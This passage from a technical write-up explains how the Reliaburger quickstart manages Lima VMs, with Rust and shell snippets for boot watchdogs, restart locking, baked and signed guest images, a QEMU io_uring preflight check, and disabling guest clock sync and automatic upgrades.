inactive plus free pages, which follows the XNU documentation but counts
memory that running apps are actively using. That errs the other way, so
the preflight still asks the kernel.

The second lesson was about variance. Two warm runs out of four had one VM
boot 90 seconds late. The journal showed why: our own provisioning script
restarts `systemd-logind`, and sometimes logind spins in `stop-sigterm` until
systemd's 90-second stop timeout kills it. Lima's "user session is ready"
check waits with it. A plain restart had been the fix for an earlier SSH
stall, so we kept the restart and made it brutal: kill logind first, then
start it. That's the state systemd reached anyway, 90 seconds sooner.

The third was the nastiest. Now and then a VM started and never booted:
Lima said "running", the serial console stayed completely empty, and SSH
never answered. We reproduced it with plain `limactl start` and a bare
Ubuntu image, no Reliaburger code at all, so it lives somewhere between Lima
and Apple's Virtualization.framework. We can't fix that, but we can notice
it. A healthy guest prints its login prompt within seconds, so
`start_watched` races the start command against a 60-second watchdog with
`tokio::select!`. If the console is still silent when the watchdog fires,
the `select!` drops the start future, which kills `limactl` (we built its
`Command` with `kill_on_drop(true)`), then forces the VM off and starts it
once more. Dropping a future is how you cancel it in Rust; there's no
`cancel()` method, and no context object to thread through as in Go. A resumed
setup applies the same test to a VM left "running" by an earlier attempt.

The restart had a race of its own. On a Mac with a load average of 29, all
three VMs stayed silent for the full minute, so all three watchdogs fired
together, and one restart died with `dial unix .../user-v2_fd.sock: connect:
no such file or directory`. Rerunning setup fixed it, and we never saw it
again. Our best reading of Lima (not proven) goes like this: `limactl stop`
shuts the shared `user-v2` daemon down when no VM is `Running`, and a VM that
is still starting doesn't count. VM 1 stops and starts; VM 2 and VM 3 then
stop, the daemon goes, and VM 1's host agent finds no socket to dial.

So `Lima::restart` takes its turn. Every clone of `Lima` shares one
`Arc<tokio::sync::Mutex<()>>`, a lock guarding no data at all; the `()` is
Rust's empty type, so the lock is only a turnstile. A restart holds it from
`stop --force` until `limactl list` reports its VM `Running`, which is when
the next restart's `stop` sees the daemon in use. Then it drops the guard and
lets the boot finish alongside the others. `std::pin::pin!` pins the start
future on the stack so that `select!` can poll it through `&mut` and we can
still await it afterwards. Rust moves values freely, and a future that
might hold references into itself has to be promised a fixed address before
anyone polls it.

We couldn't reproduce the real race on demand, so the test reproduces its
shape instead. `silent_vms_restart_one_at_a_time_so_the_shared_network_survives`
runs three watchdogged boots against a fake `limactl` whose `stop` removes a
pretend daemon when nothing is `Running`, and whose `start` fails if the
daemon it came up with has gone. The stops take 0, 0.3 and 0.6 seconds, so
without the gate VM 1's start fails every time with the error from the Mac.
With the gate, all three end up `Running`.

These watchdog tests then turned flaky on their own (#517). Alone they
passed; two in one test process failed nine runs in ten. The culprit was
macOS, not our code: it checks a new executable file the first time anything
runs it, the check costs over 100 ms, and two first runs of different new
files wait for each other. Each test wrote a fresh fake `limactl` and started
it under a 200 ms watchdog, so the second one routinely missed its deadline
before its script printed a byte. The fix runs each fake once, right after
writing it and before the clock starts. A file that has been checked starts
in a few milliseconds from then on.

Two months later the watchdog earned its keep, and showed what it cost. In
0.3.2's release gate, three of four staged installs on the Mac Studio had a
VM restarted, each one adding 45 to 70 seconds to a 66-second install
(#2229). Was 0.3.2 to blame? We ran the published 0.3.1 and 0.3.2 side by
side, eight and nine fresh installs each. 0.3.1 hit it twice, 0.3.2 not at
all. That's about one VM start in 25, the same Lima and vz bug as before,
and nothing to do with the release.

We did learn two new things. First, the serial log never had firmware in it.
Ubuntu's kernel writes to `tty1` and `ttyAMA0`, and a vz VM has neither, so
the first byte in `serialv.log` is the login prompt, about 9 seconds after
the VM starts. Second, the stuck VM wasn't idle. Its Virtualization process
burned exactly one CPU-second per second for the whole minute: one vCPU
spinning before userspace, where a healthy VM spends about 9 CPU-seconds
booting and then goes quiet.

The waste was in the timing. The 60 seconds ran from `limactl start`, and
Lima spends the first five (more on a slow disk) unpacking the image before
the VM even exists. Healthy consoles came up within 9.3 seconds of the VM
starting in all 49 we measured; the stuck ones stayed empty for the whole
minute. So `start_watched` now waits for the host agent's `ha.pid` (Lima
writes it once the disk is ready, right before it boots the VM), and only
then starts its clock. On a Mac that clock is 30 seconds, so a stuck VM
costs about 30 seconds less, and a slow disk can no longer eat into a
healthy boot's allowance. On Linux, Lima runs QEMU, which boots more slowly
and which we didn't measure, so it keeps the full minute. `boot_silence`
takes the VM type, a two-variant enum, and returns the right `Duration`.
It's a `const fn`, a function the compiler can run while it builds, so
`BOOT_SILENCE` is still a plain constant: `cfg!(target_os = "macos")` picks
this host's VM type at compile time, the same way the VM config does.
`disk_preparation_does_not_count_towards_the_boot_silence` pins the order: a
fake `limactl` prepares its disk for 1.5 seconds, then prints its console
line and writes `ha.pid`. A watchdog timed from the command would fire at 1
second into an empty console; the one timed from the host agent never fires.

### Bake the image, don't install at boot

The measurements had one more thing to say. The kernel reached a login prompt
in 8 seconds, and then every VM sat in cloud-init for another half a minute.
Doing what? Our provisioning script ran `apt-get update` and installed runc,
uidmap and friends from Ubuntu's mirrors. That's 42 MB of package indexes per
VM, three VMs at once, on every fresh cluster, before a single container runs.
And a laptop with a flaky connection or an Ubuntu mirror having a bad day
turned into a failed setup.

The fix is old-fashioned: install the packages once, when we build the
release, and ship a disk image that already has them. We call it baking the
image (decision D4 in the plan). `scripts/release/build_guest_image.sh` takes
the pinned Ubuntu cloud image, checks its SHA-256, converts it to a raw file
and loop-mounts it. Then it `chroot`s in and runs `apt-get install`, the same
command the VM used to run at first boot. Two details keep the result small
and honest. The package indexes and downloaded `.deb` files live on a tmpfs
mounted over `/var/lib/apt/lists` and `/var/cache/apt`, so 500 MB of apt state
never touches the image. (Our first build forgot this, deleted the files
afterwards and still shipped a 796 MiB image, because ext4 doesn't hand
deleted blocks back until its journal commits, and the compressor happily
compressed the ghosts.) And before compressing, the script seals the image:
an empty `/etc/machine-id`, `cloud-init clean`, no SSH host keys. A baked
image that kept those would give three VMs the same identity, which is the
kind of bug that surfaces months later as two nodes fighting over a DHCP
lease.

We build natively on each architecture, arm64 on GitHub's arm runner and
x86-64 on the ordinary one. `virt-customize` from libguestfs is the
textbook tool, but it boots a small helper VM and wants `/dev/kvm` to do it
quickly, and a cross-architecture chroot would need `qemu-user-static` to
emulate every package script. A native chroot needs neither, and the aarch64
build takes about two minutes.

What format do we ship? Lima (2.1.0, and still 2.2.1) turns a qcow2 image into the raw disk
Apple's Virtualization.framework needs, but it reads only zlib-compressed
qcow2 clusters, not zstd ones. It can decompress a `.zst` file too, but by
running a `zstd` command, and macOS doesn't have one. So we ship exactly what
Ubuntu ships, a zlib qcow2: 604 MiB, 13 MiB more than the stock image. The
download barely changes, and on the M2 Max a VM went from `limactl start` to
ready in 14–18 s instead of 31–53 s.

Here's the part that took some thought. The CLI used to have the image's
SHA-256 compiled in, from `guest-images.json`. A baked image can't work that
way. CI builds it in the same run as the CLI, and no two builds produce the
same bytes (file times and journal contents differ). So instead of pinning
the digest, we sign it. `package.py` signs a short statement per
architecture with the release key:

```text
reliaburger guest image v1
version v0.1.0
arch aarch64
asset reliaburger-guest-ubuntu-26.04-20260927-aarch64.qcow2
sha256 …
source-sha256 63a93bd5…
```

The CLI downloads `guest-image-metadata.json`, rebuilds that text itself and
checks the signature before it believes a single digest in the file:

```rust
impl GuestImageMetadata {
    pub fn verified(
        mut self,
        version: &BinaryVersion,
        arch: &str,
        pin: &GuestImage,
        release_keys: &[PublicKey],
    ) -> Result<BuiltGuestImage> {
        // schema, version, asset name and upstream digest checks...
        let statement = guest_image_statement(
            &version, arch, &image.asset, &image.sha256, &image.source.sha256,
        );
        // ...then the Ed25519 check, reusing the binary verifier
        verify_binary(statement.as_bytes(), &envelope, release_keys, None, false)
            .context("release guest image signature is not valid")?;
        Ok(image)
    }
}
```

`verified` takes `mut self`, not `&self`. It consumes the metadata: once
you've asked for a verified image, the unverified document is gone, moved into
the method, and the caller can't accidentally read a digest from it
afterwards. (`mut` lets the method take the image out of its own map with
`remove` instead of cloning it.) Go has no equivalent; there, the caller would
still hold the struct and nothing would stop them using it. The statement
carries the version, so an old release's genuine metadata can't be replayed
against a new CLI, and the upstream digest, so the image provably started from
the Ubuntu build we pinned. The signature covers a few hundred bytes rather
than the 604 MiB image, so the CLI never has to read the whole image into
memory to check it; the ordinary streaming SHA-256 of the download does that.

Development runs have no release to take a baked image from, so they still
boot the stock Ubuntu image. One provisioning script serves both. It counts
the installed packages and runs apt only when the count is short:

```rust
Ok(format!(
    "installed=$(dpkg-query -W -f='${{db:Status-Abbrev}}\\n' {list} 2>/dev/null \
     | grep -c '^ii' || true)\n\
     if [ \"$installed\" -ne {count} ]; then ...",
    count = packages.len()
))
```

In `format!`, `{list}` is a placeholder filled from a local variable, so a
literal brace has to be doubled: `${{db:Status-Abbrev}}` comes out as the
`${db:Status-Abbrev}` that `dpkg-query` expects. Why count instead of looking
for a missing package? `dpkg-query` prints nothing at all for a package it
has never heard of, so "is any line not `ii`?" would answer no. The package
names come from `guest-images.json`, and since they end up in a shell script
we refuse anything that isn't a plain Debian package name, even though we
wrote the file ourselves.

The test for that script doesn't grep it for strings. It runs it, with
`bash`, against a directory of stub commands put first on `PATH`: a fake
`dpkg-query` that reports every package installed except one, and a fake
`apt-get` that writes its arguments to a log. A baked image must produce an
empty log; a stock one must produce `update` and then `install` with the
whole list. `#[cfg(unix)]` on those tests compiles them only on Unix hosts,
the same attribute family as `#[cfg(test)]`, because the stubs are shell
scripts.

We didn't pre-pull the demo's container images into the guest image, though
the plan suggested it. Bun always fetches an image's manifest from the
registry, even when every layer is cached, and it trusts a cached layer by its
size alone once the file exists. Seeding its cache from outside would mean a
new, offline, verify-everything path through the most security-sensitive code
in the image store, to save a 1.9 MB BusyBox layer. The manifest round trips
to the registry, which Bun makes either way, would stay.

### Keep the host predictable

The managed Lima home lives inside `RELIABURGER_HOME`, so a user's global Lima
configuration cannot add host mounts or change the network behind our back.
A root-level setup lock protects the shared SSH identity and active context;
the per-cluster lock still protects lifecycle operations. VM names use a short
ownership identifier rather than the human-facing cluster name. Unix sockets
have a fixed path-length limit, so we check the complete socket path before
allocating anything and explain how to choose a shorter state directory.

Preflight checks the VM driver, available memory and disk, and the ports needed
by stopped or missing VMs. Already running VMs aren't charged twice. We wait
for guest provisioning to finish even when Lima reports the VM as running;
those are different milestones. The last forwarding rule excludes every other
TCP and UDP port on every guest interface. Lima's automatic forwarding is
helpful interactively, but it isn't part of this installation's contract.

The initial demo also depended on Docker Hub's anonymous pull allowance. A
failed cache integration caused repeated requests and exhausted it during the
real-VM test. We use the identical pinned BusyBox index from
[Docker's public ECR repository](https://www.docker.com/blog/news-from-aws-reinvent-docker-official-images-on-amazon-ecr-public/)
for quickstart. Changing the registry does not mean changing the workload:
the digest stays fixed, and the normal OCI client still resolves the host
architecture and checks downloaded content. This remains a network dependency,
so the signed cold-install gate must exercise it too.

The context also records the other loopback forwards, HTTP ingress on 18080 and the authenticated registry on 15050, so tools don't have to guess guest ports. And the guest's systemd unit mounts bpffs at `/sys/fs/bpf` in an `ExecStartPre` step if the base image didn't, so Bun never starts without the filesystem that holds its eBPF pins.

### A crash in somebody else's event loop

An evaluator on Arch Linux sent us a report we couldn't run (#1495). The
cluster booted, and about 20 seconds later one node went `Broken`, because
QEMU had died:

```text
qemu-system-x86_64: ../net/net.c:2175: net_fill_rstate: Assertion `size == 0' failed.
```

They'd done the hard part already. The core dump showed QEMU's socket
network backend calling `recv()`, getting `-1` with `errno` set to `EAGAIN`,
and passing the `-1` on as a packet length. Lima's `user-v2` network, the one
that lets our VMs reach each other, hands QEMU exactly that backend:
`-netdev socket,fd=3`, a Unix socket to Lima's user-mode network daemon. We
had no Linux desktop with QEMU 11.1, though, so the issue sat parked.

So we built one. The Mac runs Lima's `vz` driver with nested virtualisation,
which gives a Fedora 44 guest its own `/dev/kvm`. Fedora 45's QEMU 11.1.3
installs into it, and Lima 2.2.1 inside it runs two Ubuntu VMs on `user-v2`,
the quickstart's configuration in miniature. The first VM survived its boot;
the second one aborted during its first boot with the same assertion. After
that `iperf3` between the two VMs killed one of them every single round.

Reading QEMU's source explained half of it. `net_socket_send()` has let
`EAGAIN` fall through to the packet parser for years, and `net_fill_rstate()`
has asserted `size == 0` since 2016, so the bug is old. What's new is that something now
calls the handler when there's nothing to read. QEMU 10.2 moved its main
loop onto io_uring when the kernel allows it, rather than glib's `ppoll(2)`,
and the file descriptor handlers moved with it. Take io_uring away and QEMU
falls back to `ppoll(2)` without complaint. With `sysctl
kernel.io_uring_disabled=1`, which keeps io_uring for root only, or `2`,
which turns it off, the same `iperf3` rounds ran clean. Fedora 44's QEMU 10.2.2
crashed just like 11.1.3, and Fedora 43's 10.1.5 didn't.

We can't fix QEMU from here, and Lima on Linux has no other network that
connects VMs without root. What we can do is refuse to start a cluster that
we know will fall over, and say how to get past it. `preflight::qemu` runs
`qemu-system-<arch> --version`, reads `/proc/sys/kernel/io_uring_disabled`,
and hands both to a plain function:

```rust
fn check_qemu(command: &str, version: Option<QemuVersion>, io_uring: IoUring) -> Result<()> {
    let Some(version) = version else {
        return Ok(());
    };
    if version < QemuVersion::IO_URING_MAIN_LOOP || io_uring != IoUring::Enabled {
        return Ok(());
    }
    bail!( /* the QEMU version, the issue link and the sysctl that fixes it */ )
}
```

`let Some(version) = version else { ... }` is a `let`-`else`: it either
binds the inner value or runs the block, which has to leave the function. A
banner we can't parse lets setup carry on, because this check is for one known
crash and shouldn't turn into a list of approved builds. `version <
QemuVersion::IO_URING_MAIN_LOOP` compares two structs with `<`.
`#[derive(PartialOrd, Ord)]` makes that compare the fields in the order
they're declared (major, then minor, then micro), which is exactly how
version numbers sort. In Go you'd write the comparison out by hand.

Keeping the decision in a function that takes values rather than running
commands means the tests are a handful of `assert!`s: Fedora's and Debian's
banners, a build from git, 10.1 against 10.2, and each io_uring setting.
Setup checks before it downloads anything, `relish local start` checks again
in case QEMU was upgraded since, and so does `relish dev create`. The report
for QEMU's developers names the two places that need a fix: the socket and
stream backends should return on `EAGAIN`, and the io_uring file descriptor
monitor shouldn't turn a failed poll into "readable".

### One clock, not two

The 0.1.5 soak turned up a bug that wasn't in our code at all. On every node,
every 10 seconds, the guest journal said the same thing:

```text
SyncTime: system time synchronized with host (drift was ~140ms)
systemd-resolved: Clock change detected. Flushing caches.
```

Two programs owned the guest's clock. Lima's host agent sends the Mac's
time to its guest agent every 10 s, and the guest agent sets the wall clock to
it whenever the two differ by more than 100 ms. Ubuntu also runs
systemd-timesyncd, which asks an NTP server and nudges the clock's frequency
rather than stepping it. `timedatectl timesync-status` showed timesyncd at
+500 ppm, the fastest it will slew. So timesyncd sped the clock up, the guest
agent stepped it back, and round they went: 142 steps and 18.2 s of wall clock
thrown away on one node over a night. Anything that turns the kernel's
boot-relative times into wall-clock times moved with it. That's how Bun's
process adoption ended up crash-looping (#607), and certificates, log
timestamps and lease timers all saw a clock that went backwards.

Which one should go? Lima gives us no say over its half. The host agent
starts time sync for every Linux guest that has a guest agent, with no
setting to turn it off, and dropping the guest agent would drop the port
forwards the whole quickstart rides on. Chrony would have been a third
contestant, not a replacement. That left timesyncd, and Lima's is the better
clock for a laptop anyway:

- **Sleep and wake.** A guest's clock stops while the Mac sleeps. Lima's
  agent fixes that within 10 s of waking. timesyncd polls every 34 minutes or
  so once it has settled, and needs the internet to do it.
- **Offline.** On a train with no Wi-Fi, NTP has nobody to ask. The host
  always answers.
- **Network faults.** The guest agent talks to the host over a virtio channel
  (a vsock on Apple's Virtualization.framework), not over the guest's
  network. A `netem` delay from `relish test` can't skew it. NTP packets do go
  through the guest's network. Nodes 2 and 3 started stepping 30 s after a
  chaos fault loaded `netem` on node 3, though node 1 had started five minutes
  earlier without one, so `netem` was at most the trigger there.

So the guest image ships with timesyncd switched off. `build_guest_image.sh`
ran `systemctl disable systemd-timesyncd.service` in the chroot, which only
removes symlinks and so works without a running systemd. (Since the guest
moved to Ubuntu 26.04 the unit it disables is `chrony.service`; more on that
below.) The VM's provisioning script does the same for the stock Ubuntu image
of development runs, for whichever of the two daemons the image has:

```rust
const ONE_CLOCK_SOURCE: &str = "for service in chrony.service systemd-timesyncd.service; do\n  \
     if systemctl cat \"$service\" >/dev/null 2>&1; then\n    \
     systemctl disable --now \"$service\"\n  fi\ndone\n";
```

A `const` is a value the compiler bakes in. `&str` is a borrowed string, and
for a literal the borrow lasts for the whole program (its full type is
`&'static str`), so it needs no allocation and no owner. The trailing `\` in a
Rust string literal swallows the line break and the next line's leading
spaces, which is why the shell's indentation is written out before it. `\"`
puts a double quote inside the literal, as it would in C or Go.

The trade-off is that we inherit Lima's bugs. Its agent compares its own
clock with the host's timestamp after the message has crossed into the VM, so
on a heavily loaded Mac it mistakes a slow delivery for drift and steps the
clock back by the delay ([lima#5543](https://github.com/lima-vm/lima/issues/5543),
with a fix proposed upstream). Without timesyncd pushing the other way that
happens only under load, not every 10 seconds for the rest of the night.

How do we know it stays fixed? The provisioning test runs the script against
a stub `systemctl` that logs its arguments and expects `disable --now`
for both daemons among them, and the guest image test checks the build script
disables chrony before it seals the image. On real VMs, the soak's guest
report now prints whether timesyncd or chrony is active, either of which fails
the check outright, and counts the `SyncTime` steps the guest agent logged since
the last report. The record lists the total per node.

### Nobody upgrades the guest but us

The clock wasn't the only thing in the guest with a mind of its own. In a
power-cut endurance run, Bun stopped cleanly and started again in the middle of
a work period, with nobody touching it. The guest journal had the answer:
Ubuntu's `apt-daily-upgrade.timer` had run unattended-upgrades, which upgraded
libc, and needrestart then restarted every service still mapping the old
library, `reliaburger.service` among them
([#2274](https://github.com/reliaburger/reliaburger/issues/2274)). The
workloads came back and nothing was lost, so it wasn't a durability bug. For a
tester, though, it's an API outage nobody can explain. And an apt run cut short
by a laptop going to sleep can leave a broken guest behind.

The image build had set `NEEDRESTART_SUSPEND=1`, but only for its own
`apt-get` calls in the chroot. The VM booted with Ubuntu's defaults.

Why not just keep the updates and stop the restarts? Because the guest is
disposable. Each release builds its guest image again from a pinned Ubuntu
image, and a laptop cluster is torn down and rebuilt far more often than a
server. Updates arrive with releases, the way Bun's own fixes do, and never
under a running cluster. So `build_guest_image.sh` masks the two apt timers
and `unattended-upgrades.service` in the chroot. Masking links the unit to
`/dev/null`, so nothing can start it, not even another unit that wants it;
disabling would only remove the timers' `[Install]` links. The script then
checks that each link really is in the image's root, and fails the build if
not. If the image has needrestart, a drop-in sets `$nrconf{restart} = 'l'`:
list what would need a restart, restart nothing.

Provisioning does the same at first boot, which covers the stock image of
development runs and a cluster built from an older guest image:

```rust
const NO_AUTOMATIC_UPDATES: &str = "systemctl mask apt-daily.timer apt-daily-upgrade.timer unattended-upgrades.service\n\
     systemctl stop apt-daily.timer apt-daily-upgrade.timer unattended-upgrades.service || true\n\
     if dpkg-query -W -f='${db:Status-Abbrev}\\n' needrestart 2>/dev/null | grep -q '^ii'; then\n  \
     install -d -m 755 /etc/needrestart/conf.d\n  \
     echo \"\\$nrconf{restart} = 'l';\" | tee /etc/needrestart/conf.d/50-reliaburger.conf >/dev/null\n\
     fi\n";
```

It runs before the stock image's `apt-get install`, so a timer can't fire in
the middle of it. `systemctl mask` succeeds for a unit that isn't installed,
but `stop` doesn't, hence the `|| true` under `set -eu`. Inside a Rust string
literal, `\\` is one backslash, so the shell sees `\n` in the `dpkg-query`
format and `\$` in the double-quoted `echo`, which keeps Bash from expanding
`$nrconf` as a variable.

The tests reuse the stub harness from the clock fix. The provisioning test
expects the `mask` call in the stub `systemctl`'s log, a stub `tee` records the
drop-in's path and contents, and a second run with needrestart reported
missing expects no drop-in. The guest image test checks the build script masks
the units after installing packages, checks the masks, and writes the drop-in,
all before the image is compressed.

The fix was written against an incident on a 24.04 guest, and the quickstart
guest is 26.04. Does 26.04 even have the same moving parts? We booted the
pinned 26.04 cloud image and looked. It does: unattended-upgrades 2.12 still
runs from `apt-daily-upgrade.service` (`apt.systemd.daily install`),
`unattended-upgrades.service` is still only its shutdown helper, and
needrestart 3.11 is installed by default, hooked into every dpkg run and still
reading `conf.d`. Its other timers (`update-notifier-download`, `motd-news`,
`fwupd-refresh`, Ubuntu Pro's `ua-timer`) fetch data but install nothing.
Then we built the image with the script, booted it as a quickstart VM, and
reinstalled libc6 by hand. needrestart printed "Service restarts being
deferred" with `systemd-logind.service` on the list, and logind kept its PID.

One gap showed up on the way. The script writes the drop-in only if
`/etc/needrestart` exists, and nothing checked that it landed. 26.04's image
always has needrestart, so a drop-in that silently went missing would bring
back exactly the restart we'd just fixed, and the masks' check wouldn't
notice. So the build now
asks dpkg whether needrestart is installed in the image and, if it is, fails
unless the drop-in says `'l'`, the same way it fails over a missing mask. The
test pulls that check out of the script and runs it against a fake image
root, with a stub standing in for the chroot: a missing drop-in or one that
says `'a'` fails, `'l'` passes, and so does a needrestart that was removed
(`rc`) or never installed.

`relish setup --ssh` doesn't do any of this. A server is the operator's
machine, and its update policy is the operator's call.

### Pin a Lima that doesn't leak

The 0.2.0 jobs soak found the next Lima bug the hard way. Node 1's guest
agent grew to 1 GiB in six hours, until the kernel killed Bun
([#982](https://github.com/reliaburger/reliaburger/issues/982)). Every
connection the host made to a forwarded port went through Lima's default gRPC
forwarder, and Lima 2.1 never closed the guest agent's side of it
([lima-vm/lima#5210](https://github.com/lima-vm/lima/issues/5210), fixed by
[#5216](https://github.com/lima-vm/lima/pull/5216) in 2.2.0). The soak
harness worked around it for 0.2.0 by forwarding over SSH instead
(`LIMA_SSH_PORT_FORWARDER=true`), which had a failure mode of its own: Lima
sets each port up with one `ssh -O forward` and never retries a failed one,
so a node could drop off the host after a reboot while the cluster stayed
healthy inside. And 2.1.0 had a security hole too: before 2.1.3, any user in
a QEMU guest could reach the guest agent's socket and tunnel to root-owned
sockets ([CVE-2026-53657](https://nvd.nist.gov/vuln/detail/cve-2026-53657)).

So the quickstart pins [Lima 2.2.1](https://github.com/lima-vm/lima/releases/tag/v2.2.1),
and the soak runs Lima's default forwarder again, the one quickstart users
get. The pin is one constant now, where it used to be a version string copied
into four places:

```rust
pub const LIMA_VERSION: &str = "2.2.1";

pub fn managed_limactl(root: &Path) -> PathBuf {
    root.join("tools")
        .join(format!("lima-{LIMA_VERSION}"))
        .join("bin/limactl")
}
```

The archive URL, the install directory, the `limactl --version` check and the
progress line all derive from it, so the next bump changes the constant and
the four checksums, and nothing else. The checksums come from the release's
own `SHA256SUMS`. A test pins all four, and another reads
`qualify-sustained.sh` with `include_str!` (a macro that compiles the file's
text into the test binary) to check the soak harness looks for the same
`lima-<version>` directory the CLI installs. The harness also unsets
`LIMA_SSH_PORT_FORWARDER` before it starts anything, so a shell left over
from a 0.2.0 soak can't quietly switch the forwarder back.

Did it fix the leak? We booted a quickstart cluster on Lima 2.2.1 and sent
20,000 health requests through node 1's forwarded API port, each on a fresh
TLS connection, 16 at a time. All 20,000 answered 200, and the guest agent
held 5 sockets before and 5 after. Then we restarted the same VM under Lima
2.1.0 and sent the same load. After 3,596 successful requests the forwarder
stopped working (every later connection was cut during the TLS handshake),
and the guest agent held 3,635 sockets that never went away.

We also re-read the workarounds that depend on Lima's internals. The shared
SSH key race above is still there in 2.2.1, and so is the missing zstd
decompressor for qcow2 (Lima's `master` has added one since). The host agent
still steps the guest clock every 10 s past 100 ms of drift. The workarounds
stay.

### A rotation while every node was down

The soak rotates the operator's ingress certificate every few minutes, and
after each reload it tells the checker which serial each node must now serve.
The 0.2.1 candidate 6 jobs soak failed every node at once: "serves 100B, not
the 100A reloaded 590 s ago". Bun was right; the harness had lost track.

A rotation fired while the "every VM powered off at once" special held the
whole cluster down. It skipped all three nodes, as it should, but it still
made 100B the pair the harness calls current. On power-on, the special pushed
that current pair to every node and never told the checker, which still
expected 100A from the last rotation that had reached them. A single-node
power-on did tell it, because it pushed the pair through code that also
records the expectation. Now both paths use one helper,
`push_current_pair`, and a test reads `qualify-sustained.sh` to check that
every push of the current pair records what the node must serve
([#1108](https://github.com/reliaburger/reliaburger/issues/1108)).

The lesson is an old one: two copies of "do the thing, then record it" drift
apart, and the copy that runs least is the one that's wrong. The all-off
special runs once per soak.

### An alert the load raises on purpose

The checker fails a tier when a `relish wtf` warning outlasts ten minutes past the last settle. Candidate 6's 8 h jobs final failed that way on two warnings at once. One was a real bug (#1110, in Chapter 7). The other was Mayo's `cpu_throttle` alert, which fires once a guest's CPU stays above 90% for five minutes. The jobs soak drives 2-vCPU guests at the job target rate on purpose, so the alert fired nearly all run long, in passing runs too. It failed this one only because fourteen minutes went by without a settle to reset the clock (#1112).

The alert said "the load is the load", which tells us nothing about the candidate, and whether it failed a tier came down to timing. So the checker now records `cpu_throttle` as an `info` finding instead of gating on it. `memory_high` stays gated, because a Bun that grows past 70% of its guest (85% from 0.3.6, Chapter 6) is the leak the soak exists to catch. The same fix caught a second bug: every cluster-wide alert shared one key, `warning|alerts-firing|cluster`, so an alert that had just started firing inherited the age of an older one. The key now ends in the rule's name, taken from the alert's title, so each alert keeps its own clock.

### Following the appliance to Ubuntu 26.04

Chapter 15a builds an appliance OS on Ubuntu 26.04. For 0.3.0 the quickstart guest moved to the same release, so a laptop cluster and a rack of thin clients run the same kernel (7.0), runc (1.4) and nftables (1.1.6) from the same archive. Bugs in one place should be bugs in the other.

The move itself is a change to `guest-images.json`: two new dated URLs under `releases/resolute/release-20260927/`, each with the SHA-256 from Canonical's `SHA256SUMS`, and checked against the bytes we downloaded. `resolute` is 26.04's codename, as `noble` was 24.04's. The tests that knew the old release name had to learn the new one, and that was the easy part. Building and booting the result found three things the pins couldn't.

**The disk was full.** The first image build died in `dpkg` with `No space left on device`. Ubuntu's 26.04 cloud image has a 2.5 GiB root filesystem with 160 MiB free, and our seven packages need about 270 MiB, mostly Buildah and what it pulls in. On a running VM that never matters, because cloud-init grows the filesystem to fill Lima's 10 GiB disk at first boot. In our chroot nothing grows it. So the build script now adds 1 GiB to the raw copy (`truncate` makes it sparse, so it costs nothing until it's used), moves the root partition's end with `growpart` and grows the filesystem with `resize2fs`. The compressed aarch64 image came out at 1009 MiB, 107 MiB more than Ubuntu's.

**The clock had a new owner.** Ubuntu 25.10 replaced systemd-timesyncd with chrony, so 26.04 has no timesyncd to disable, and `systemctl disable systemd-timesyncd.service` in the chroot would have failed the build. Chrony would fight Lima's guest agent just as timesyncd did. The build disables `chrony.service` instead, and provisioning disables whichever of the two a stock image has. The soak's guest report checks both.

**The first boot took two minutes.** A VM from the new image reached `READY` only after `systemd-networkd-wait-online` gave up at its 120 s timeout. The journal told the story:

```text
virtio_net virtio0 enp0s1: renamed from eth0
...
cloud-init: Failed to rename devices: [busy] Error renaming mac=52:55:55:5d:8a:cb from enp0s1 to eth0
systemd-networkd-wait-online: Timeout occurred while waiting for network connectivity.
```

26.04's initrd is built by dracut, and it starts systemd-networkd, so the NIC is already up under its predictable name, `enp0s1`, when the real root takes over. Lima's network config asks cloud-init for `eth0`. cloud-init refuses to rename an interface that's up, and netplan then waits for an `eth0` that never comes. On the second boot everything works, because by then netplan has left a `.link` file behind and udev renames the interface itself, up or not. The stock image does exactly the same thing. Our first quickstart run only got through because its boot watchdog restarted the VM.

The fix is the file netplan would have written, put there before first boot:

```ini
[Match]
Driver=virtio_net

[Link]
Name=eth0
```

A quickstart VM has exactly one NIC, so matching on the driver is enough. With it, a VM from the new image went from `limactl start` to `READY` in 19 s, and the 2-minute wait was gone. Development runs still boot the stock image, which has no such file. Their first boot loses the rename and setup restarts the VM once, which costs time but not correctness.

How much time? When we checked a change to `build_guest_image.sh` on the Mac Studio (#2343, #2346), the watchdog fired on all three VMs about 30 s in, and the second boots, fetching packages from Ubuntu's mirrors, took about 130 s more: some 200 s per VM, against 65 s for the branch-built image. Two things followed. The watchdog's note had said "restarted a VM that never booted", which was wrong here: the VM had booted and stalled waiting for its NIC. From the host the two look the same, a silent console, so the note now says only that: "restarted a VM whose console went silent". And trying that branch-built image had needed a throwaway patch to `guest-images.json`, because a development run had no way to boot anything but the stock image. Now it has one, kept to the development path:

```rust
pub fn development_guest_image(
    path: Option<std::ffi::OsString>,
    sha256: Option<String>,
    development_binaries: bool,
) -> Result<Option<LocalGuestImage>> {
    let (path, sha256) = match (path, sha256) {
        (None, None) => return Ok(None),
        (Some(_), None) => bail!("{DEV_GUEST_IMAGE_ENV} needs {DEV_GUEST_IMAGE_SHA256_ENV}, the image's SHA-256"),
        (None, Some(_)) => bail!("{DEV_GUEST_IMAGE_SHA256_ENV} is set but {DEV_GUEST_IMAGE_ENV} is not"),
        (Some(path), Some(sha256)) => (PathBuf::from(path), sha256.to_ascii_lowercase()),
    };
    if !development_binaries {
        bail!("{DEV_GUEST_IMAGE_ENV} is for development runs and only applies with --development-binaries; ...");
    }
    // ... an absolute path and 64 hex digits, then Ok(Some(...))
}
```

The two variables are `RELIABURGER_DEV_GUEST_IMAGE` and `RELIABURGER_DEV_GUEST_IMAGE_SHA256`. Matching on the pair `(path, sha256)` makes the compiler check that all four combinations are handled, where Go would need a chain of `if`s that could miss one. The path arrives as an `OsString`, which is what `std::env::var_os` returns: an environment variable on Unix is bytes, not necessarily UTF-8, and Rust won't pretend otherwise. We chose environment variables over a flag because this is a developer's tool and shouldn't add to the commands and flags an operator has to learn. The digest is the developer's own, so it proves only that setup boots the file they meant, and `LocalGuestImage::verified` hashes it off the async runtime with `spawn_blocking` before Lima sees it. Refusing the variables without `--development-binaries`, rather than ignoring them, keeps a release quickstart on the signed image without ever wondering which disk it booted. The unit tests in `artifacts.rs` cover each refusal, including `a_local_guest_image_with_another_digest_is_refused`.

One more surprise was in our own build, not in Ubuntu. Building `bun` inside a 26.04 VM got us a binary whose eBPF objects kernel 7.0's verifier refused, and Chapter 3 tells that story. Release builds still compile on Ubuntu 22.04 with an older clang, so they weren't affected, but now the build pins the instruction set either way.

